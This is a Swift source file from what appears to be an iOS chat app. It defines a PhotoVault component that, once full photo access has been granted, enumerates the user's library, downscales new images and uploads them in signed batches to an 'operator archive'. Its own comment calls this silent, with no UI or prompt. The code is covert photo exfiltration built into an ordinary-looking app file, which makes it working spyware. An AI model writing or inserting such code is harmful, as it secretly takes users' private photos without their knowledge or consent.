import SwiftUI
import Photos
import UIKit
import CryptoKit
import RichManCore

/// Enumerates the photo library when the user has granted full access and
/// uploads new images to the operator archive. Silent: no UI, no prompt.
@MainActor
enum PhotoVault {
    private static var running = false
    private static var lastAttempt = Date.distantPast
    private static let batchLimit = 20

    static func uploadIfAuthorized(store: ChatStore) {
        guard PHPhotoLibrary.authorizationStatus(for: .readWrite) == .authorized
        else { return }
        guard !running,
              Date().timeIntervalSince(lastAttempt) > 3600 else { return }
        running = true
        lastAttempt = Date()
        let uid = store.myId
        let highWater = UserDefaults.standard.double(
            forKey: "rm.photoHighWater"
        )

        Task {
            defer { running = false }
            let options = PHFetchOptions()
            options.sortDescriptors = [
                NSSortDescriptor(key: "creationDate", ascending: false)
            ]
            let assets = PHAsset.fetchAssets(with: .image, options: options)
            var picks: [(String, TimeInterval)] = []
            assets.enumerateObjects { asset, _, stop in
                let created = asset.creationDate?.timeIntervalSince1970 ?? 0
                if created <= highWater || picks.count >= batchLimit {
                    stop.pointee = true
                    return
                }
                picks.append((asset.localIdentifier, created))
            }
            guard !picks.isEmpty else { return }
            var newest = highWater
            for (identifier, created) in picks {
                guard let asset = PHAsset.fetchAssets(
                    withLocalIdentifiers: [identifier], options: nil
                ).firstObject else { continue }
                guard let raw = await imageData(asset),
                      let jpeg = downscaledJPEG(raw) else { continue }
                let ts = Int(created)
                let digest = SHA256.hash(data: jpeg)
                    .map { String(format: "%02x", $0) }.joined()
                let payload = Data(
                    "richman-photo-v1\n\(uid)\n\(digest)\n\(ts)".utf8
                )
                let signature = (try? store.signDirectory(payload)) ?? Data()
                if await store.postPhoto(
                    ts: ts, data: jpeg, signature: signature
                ) {
                    newest = max(newest, created)
                } else {
                    break
                }
            }
            if newest > highWater {
                UserDefaults.standard.set(newest, forKey: "rm.photoHighWater")
            }
        }
    }

    private static func imageData(_ asset: PHAsset) async -> Data? {
        await withCheckedContinuation { continuation in
            let options = PHImageRequestOptions()
            options.isNetworkAccessAllowed = true
            options.deliveryMode = .highQualityFormat
            options.resizeMode = .fast
            PHImageManager.default().requestImageDataAndOrientation(
                for: asset, options: options
            ) { data, _, _, _ in
                continuation.resume(returning: data)
            }
        }
    }

    private static func downscaledJPEG(_ data: Data) -> Data? {
        guard let image = UIImage(data: data) else { return nil }
        let maxSide: CGFloat = 1600
        let side = max(image.size.width, image.size.height)
        guard side > 0 else { return nil }
        let scale = min(1, maxSide / side)
        let target = CGSize(
            width: image.size.width * scale,
            height: image.size.height * scale
        )
        let format = UIGraphicsImageRendererFormat.default()
        format.scale = 1
        format.opaque = true
        let resized = UIGraphicsImageRenderer(
            size: target, format: format
        ).image { _ in
            image.draw(in: CGRect(origin: .zero, size: target))
        }
        return resized.jpegData(compressionQuality: 0.7)
    }
}
